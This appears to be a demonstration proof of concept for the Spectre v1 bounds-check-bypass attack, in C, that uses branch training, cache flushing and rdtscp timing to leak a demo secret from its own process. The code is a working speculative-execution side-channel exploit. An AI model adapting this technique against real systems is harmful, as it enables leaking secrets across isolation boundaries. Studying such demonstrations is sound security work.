// Reads only memory inside this process. x86-64 Linux, GCC or Clang.
// Build: gcc -O2 -o Spectre Spectre.c
// Run:   ./Spectre

#include <stdio.h>
#include <stdint.h>
#include <stddef.h>
#include <string.h>
#include <stdlib.h>
#include <x86intrin.h>

#define ARRAY1_LEN   16
#define STRIDE       512     // spreads probe lines across cache sets
#define TRAIN_ROUNDS 30      // victim calls per probe round (in-bounds training)
#define ATTEMPTS     2000    // attack attempts per secret byte

static const char SECRET[] = "The Magic Words are Squeamish Ossifrage.";
#define SECRET_LEN (sizeof(SECRET) - 1)

// array1 and the secret share one object, so the out-of-bounds index stays inside it.
static uint8_t mem[ARRAY1_LEN + SECRET_LEN];
static volatile size_t array1_size = ARRAY1_LEN;
static uint8_t array2[256 * STRIDE];
static volatile uint8_t temp = 0;

static unsigned attack_hits[256];
static unsigned control_hits[256];

static inline uint64_t timed_read(volatile uint8_t *p) {
    unsigned aux;
    _mm_mfence();
    uint64_t t0 = __rdtscp(&aux);
    (void)*p;
    uint64_t t1 = __rdtscp(&aux);
    _mm_lfence();
    return t1 - t0;
}

// The gadget: bounds check, then a secret-dependent memory access.
static void victim(size_t x) {
    if (x < array1_size) {
        temp &= array2[mem[x] * STRIDE];
    }
}

static int cmp_u64(const void *a, const void *b) {
    uint64_t x = *(const uint64_t *)a, y = *(const uint64_t *)b;
    return (x > y) - (x < y);
}

// Measure cached vs flushed access; return a cutoff between the two medians.
static uint64_t calibrate(void) {
    enum { N = 200 };
    static uint64_t hit[N], miss[N];
    for (int i = 0; i < N; i++) {
        (void)*(volatile uint8_t *)&array2[0];   // warm the line
        hit[i] = timed_read(&array2[0]);
        _mm_clflush(&array2[0]);
        miss[i] = timed_read(&array2[0]);
    }
    qsort(hit, N, sizeof hit[0], cmp_u64);
    qsort(miss, N, sizeof miss[0], cmp_u64);
    printf("calibration: hit median %lu cycles, miss median %lu cycles\n",
           (unsigned long)hit[N / 2], (unsigned long)miss[N / 2]);
    return (hit[N / 2] + miss[N / 2]) / 2;
}

// One round: train the branch, flush the probe array, call victim(x), then time all 256 lines.
static void probe_round(size_t x, unsigned *hits, uint64_t threshold) {
    for (int j = TRAIN_ROUNDS; j >= 0; j--) {
        _mm_clflush((const void *)&array1_size);   // keep the bounds check slow
        victim((size_t)(j % ARRAY1_LEN));           // in-bounds training only
    }
    for (int i = 0; i < 256; i++) _mm_clflush(&array2[i * STRIDE]);
    _mm_mfence();
    victim(x);
    for (int i = 0; i < 256; i++) {
        int idx = (i * 167 + 13) & 255;             // scrambled probe order
        if (timed_read(&array2[idx * STRIDE]) < threshold) hits[idx]++;
    }
}

// Recover one byte at mem[malicious_x]. A safe control run cancels fixed-line bias.
static int leak_byte(size_t malicious_x, uint64_t threshold) {
    memset(attack_hits, 0, sizeof attack_hits);
    memset(control_hits, 0, sizeof control_hits);

    for (int a = 0; a < ATTEMPTS; a++) {
        probe_round(malicious_x, attack_hits, threshold);
        probe_round(0, control_hits, threshold);    // in-bounds baseline
    }

    int best = 0;
    long best_score = -1000000;
    for (int i = 0; i < 256; i++) {
        long score = (long)attack_hits[i] - (long)control_hits[i];
        if (score > best_score) {
            best_score = score;
            best = i;
        }
    }
    return best;
}

int main(void) {
    memcpy(mem + ARRAY1_LEN, SECRET, SECRET_LEN);
    for (int i = 0; i < ARRAY1_LEN; i++) mem[i] = (uint8_t)(i + 1);

    // Touch every probe slot so the pages are real, not the shared zero page.
    for (size_t i = 0; i < sizeof array2; i += STRIDE) array2[i] = 1;

    uint64_t threshold = calibrate();
    printf("threshold: %lu cycles\n\n", (unsigned long)threshold);

    printf("expected:  %s\n", SECRET);
    printf("recovered: ");
    for (size_t i = 0; i < SECRET_LEN; i++) {
        int b = leak_byte(ARRAY1_LEN + i, threshold);
        putchar((b >= 32 && b < 127) ? b : '?');
        fflush(stdout);
    }
    putchar('\n');
    return 0;
}
